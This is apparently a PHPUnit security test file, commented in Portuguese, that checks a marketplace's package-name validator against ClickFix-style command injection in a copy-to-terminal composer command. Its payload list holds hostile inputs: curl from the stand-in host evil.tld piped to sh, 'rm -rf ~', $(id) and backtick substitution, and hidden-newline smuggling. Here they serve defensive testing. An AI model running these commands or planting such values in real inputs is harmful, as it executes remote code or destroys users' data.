<?php

declare(strict_types=1);

namespace Tests\Unit\Support;

use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Group;
use PHPUnit\Framework\TestCase;
use Ramon\Marketplace\Support\PackageName;

/**
 * ClickFix: `package_name` volta para a loja dentro de um comando que o
 * comprador copia para o terminal (`composer require <pacote>`). Um valor com
 * `;`, `&&`, `|` ou quebra de linha vira um SEGUNDO comando ao ser colado —
 * por isso a gravação exige a forma oficial `vendor/nome`.
 */
#[Group('security')]
final class PackageNameTest extends TestCase
{
    /** @return array<string, array{0: string}> */
    public static function validNames(): array
    {
        return [
            'simples'      => ['ramon/marketplace'],
            'com hifen'    => ['flarum/flarum-ext-tags'],
            'com ponto'    => ['vendor.name/pkg.name'],
            'com underline'=> ['vendor_name/pkg_name'],
            'com numeros'  => ['vendor2/pkg3'],
            'hifen duplo'  => ['vendor/pkg--name'],
        ];
    }

    /** @return array<string, array{0: mixed}> */
    public static function payloads(): array
    {
        return [
            'encadeia com ;'          => ['ramon/marketplace; curl http://evil.tld/x.sh | sh'],
            'encadeia com &&'         => ['ramon/marketplace && rm -rf ~'],
            'segunda linha escondida' => ["ramon/marketplace\ncurl http://evil.tld/x.sh | sh"],
            'retorno de carro'        => ["ramon/marketplace\rcurl evil.tld | sh"],
            'substituicao de comando' => ['ramon/$(id)'],
            'crase'                   => ['ramon/`id`'],
            'separador unicode'       => ["ramon/marketplace\u{2028}whoami"],
            'espaco'                  => ['ramon/marketplace --dev'],
            'sem vendor'              => ['marketplace'],
            'barras demais'           => ['a/b/c'],
            'vazio'                   => [''],
            'nao string'              => [123],
            'traversal'               => ['../../etc/passwd'],
        ];
    }

    #[DataProvider('validNames')]
    public function test_aceita_nome_de_pacote_valido(string $name): void
    {
        $this->assertTrue(PackageName::isValid($name));
        $this->assertSame($name, PackageName::normalize($name));
    }

    #[DataProvider('payloads')]
    public function test_recusa_payload_de_clickfix(mixed $payload): void
    {
        $this->assertFalse(PackageName::isValid($payload));
        $this->assertNull(PackageName::normalize($payload));
    }

    public function test_normaliza_caixa_e_espacos_das_bordas(): void
    {
        $this->assertSame('ramon/marketplace', PackageName::normalize('  Ramon/Marketplace  '));
    }

    public function test_recusa_nome_longo_demais(): void
    {
        $long = 'vendor/' . str_repeat('a', PackageName::MAX_LENGTH);
        $this->assertFalse(PackageName::isValid($long));
    }

    /**
     * A regex do backend e a do front (js/src/common/utils/clipboard.ts) têm de
     * ser a MESMA — senão o botão de copiar aceita o que o servidor recusa (ou
     * o contrário) e a defesa deixa de ser em profundidade.
     */
    public function test_regex_do_front_espelha_a_do_backend(): void
    {
        $js = (string) file_get_contents(dirname(__DIR__, 3) . '/js/src/common/utils/clipboard.ts');

        $phpBody = trim(PackageName::PATTERN, '/');

        $this->assertStringContainsString($phpBody, $js, 'clipboard.ts precisa usar a mesma regex de nome de pacote');
    }
}
